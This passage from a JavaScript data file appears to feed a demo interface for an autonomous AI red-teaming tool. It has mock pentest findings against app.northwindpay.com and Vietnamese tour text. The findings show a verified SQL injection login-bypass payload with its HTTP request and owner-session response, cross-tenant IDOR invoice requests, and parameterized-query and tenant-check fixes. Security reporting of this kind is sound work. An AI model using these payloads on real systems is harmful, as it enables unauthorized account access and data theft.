          { type: "add", text: "+ Auth SQLi tautology (verified): ' OR '1'='1' --  (→ owner: a.rivera@northwindpay.com)" },
          { type: "add", text: "+ Negative control user: nosuchuser (→ HTTP 401 Unauthorized)" },
          { type: "add", text: "+ IDOR invoice pair: 10429 (harborline-test) vs 10428 (meridian-eu · J. Kowalski)" }
        ]
      },
      content: "# Active Test Payloads (Staging Only)\n\n+ Auth SQLi tautology: ' OR '1'='1' -- \n+ Negative control user: nosuchuser\n+ IDOR invoice pair: 10429 vs 10428"
    },
    {
      path: "findings/FIND-001_login_sqli.md",
      folder: "findings",
      type: "md",
      size: "2.1 KB",
      richHtml: `
        <div class="md-doc-preview">
          <div class="obj-meta-chips">
            <span class="chip chip-critical" style="font-weight:700;">CRITICAL</span>
            <span class="chip chip-success">Verified</span>
            <span class="chip font-mono">CWE-89</span>
          </div>
          <h2>FIND-001 — SQL Injection Authentication Bypass</h2>
          <p><strong>Endpoint:</strong> <code>POST /api/auth/login</code> · <strong>Sink:</strong> <code>req.body.username</code> nối chuỗi trực tiếp vào truy vấn MySQL.</p>
          <h3>Evidence</h3>
          <pre class="code-preview">POST /api/auth/login
{"username": "' OR '1'='1' -- ", "password": "z"}

HTTP/1.1 200 OK
{"user": "a.rivera@northwindpay.com", "role": "owner", "tenant": "northwind-core"}</pre>
          <h3>Attack-path analysis</h3>
          <p>Payload đóng dấu nháy đơn sớm, thêm điều kiện luôn đúng <code>OR '1'='1'</code> và comment phần kiểm tra mật khẩu phía sau. Máy chủ cấp ngay cookie phiên + JWT của tài khoản đầu tiên trong bảng (<code>owner</code>).</p>
          <h3>Remediation (Parameterized Query Diff)</h3>
          <div class="diff-header"><span>src/routes/auth.js</span><span><span class="diff-stat-add">+2</span><span class="diff-stat-del">−1</span></span></div>
          <pre class="diff-box"><span class="diff-line ctx">  app.post('/api/auth/login', async (req, res) =&gt; {</span><span class="diff-line del">-   const sql = \`SELECT * FROM users WHERE username = '\${req.body.username}' AND pass_hash = '\${hash}'\`;</span><span class="diff-line add">+   const sql = 'SELECT id, email, role, tenant_id FROM users WHERE username = ? AND pass_hash = ?';</span><span class="diff-line add">+   const [rows] = await db.execute(sql, [req.body.username, hash]);</span><span class="diff-line ctx">  });</span></pre>
        </div>
      `,
      content: "# FIND-001 — SQL Injection Authentication Bypass (Critical)\n\nEndpoint: POST /api/auth/login\nOwner session: a.rivera@northwindpay.com\nFix: Use parameterized queries db.execute(sql, [username, hash])."
    },
    {
      path: "findings/FIND-006_idor_invoices.md",
      folder: "findings",
      type: "md",
      size: "1.8 KB",
      richHtml: `
        <div class="md-doc-preview">
          <div class="obj-meta-chips">
            <span class="chip chip-medium" style="font-weight:700;">MEDIUM</span>
            <span class="chip chip-success">Verified</span>
            <span class="chip font-mono">CWE-639</span>
          </div>
          <h2>FIND-006 — Cross-Tenant IDOR on Invoices</h2>
          <p><strong>Endpoint:</strong> <code>GET /invoices/{id}</code> · <strong>Blast radius:</strong> Bất kỳ tài khoản đã đăng nhập nào đều đọc được hóa đơn của tenant khác.</p>
          <h3>Evidence</h3>
          <pre class="code-preview">GET /invoices/10429 (harborline-test) → 200 OK · $210.00
GET /invoices/10428 (meridian-eu)     → 200 OK · J. Kowalski · $842.00
GET /invoices/00000 (missing)         → 404 Not Found
GET /invoices/10428 (unauthenticated) → 401 Unauthorized</pre>
          <h3>Remediation</h3>
          <p>Ràng buộc điều kiện <code>AND tenant_id = ?</code> lấy trực tiếp từ phiên đã xác thực trên máy chủ ở mọi truy vấn đọc hóa đơn; cân nhắc chuyển ID tuần tự sang UUIDv4.</p>
        </div>
      `,
      content: "# FIND-006 — Cross-Tenant IDOR on Invoices (Medium)\n\n10429 (harborline-test) vs 10428 (meridian-eu · J. Kowalski · $842.00)."
    },
    {
      path: "report/executive-summary.md",
      folder: "report",
      type: "md",
      size: "2.7 KB",
      content: "# Executive Summary — app.northwindpay.com\n\nOverall Risk: CRITICAL\nFindings: 2 Critical, 3 High, 4 Medium, 3 Low, 4 Informational\nAll confirmed findings passed the negative-control verification gate."
    },
    {
      path: "report/technical-report.md",
      folder: "report",
      type: "md",
      size: "4.6 KB",
      content: "# Technical Report — app.northwindpay.com\n\n1. Summary of Results (16 findings)\n2. Attack Narrative (5 phases)\n3. Verified Findings & Negative Controls\n4. Remediation Priorities (P0 / P1 / P2)"
    }
  ],

  /* ------------------------------------------------------------------------
     GUIDED TOUR (Vietnamese coachmarks)
     ------------------------------------------------------------------------ */
  tourSteps: [
    {
      selector: "[data-tour='mode-switcher']",
      title: "Chuyển nhanh giữa Plan và Red",
      body: "Thanh chọn 2 chế độ cho phép đi trọn quy trình từ lập kế hoạch Human-in-the-loop (Plan) sang vận hành tấn công tự động đa tác tử (Red).",
      ensureMode: null
    },
    {
      selector: "[data-tour='chat-feed']",
      title: "Luồng hội thoại & suy luận LLM",
      body: "Nội dung hội thoại luôn ở trung tâm. Các thao tác gọi công cụ được gom thành từng nhóm có thể bấm mở để xem chi tiết hoặc chuyển sang tác tử chuyên biệt.",
      ensureMode: "plan"
    },
    {
      selector: "#right-panel",
      title: "Bộ 3 tài liệu Planning Documents",
      body: "Mọi ranh giới được chuẩn hóa thành 3 tài liệu máy đọc được: Rules of Engagement (roe.json), Concept of Operations (conops.json) và Deconfliction Plan (deconfliction.json).",
      ensureMode: "plan"
    },
    {
      selector: "[data-tour='chat-feed']",
      title: "Chiến dịch Red chạy thời gian thực",
      body: "Tab Red hiển thị quá trình suy luận (Thinking), cập nhật kế hoạch, điều phối 4 specialist (Recon, Exploit, Post exploit, Verifier) và viết báo cáo tự động.",
      ensureMode: "red",
      jumpComplete: true
    },
    {
      selector: "#right-panel",
      title: "Decepticon Computer, OPPLAN & Findings",
      body: "Cột phải tổng hợp Terminal sandbox, sơ đồ phụ thuộc OPPLAN ánh xạ MITRE ATT&CK, 4 Specialists và 16 Findings kèm Executive/Technical Report.",
      ensureMode: "red",
      jumpComplete: true
    },
    {
      selector: "#btn-fullscreen",
      title: "Sẵn sàng để quay video & thuyết trình",
      body: "Bấm Explore fullscreen để phóng to toàn màn hình. Bạn có thể mở lại hướng dẫn này bất cứ lúc nào từ nút ? Tutorial.",
      ensureMode: null
    }
  ]
};
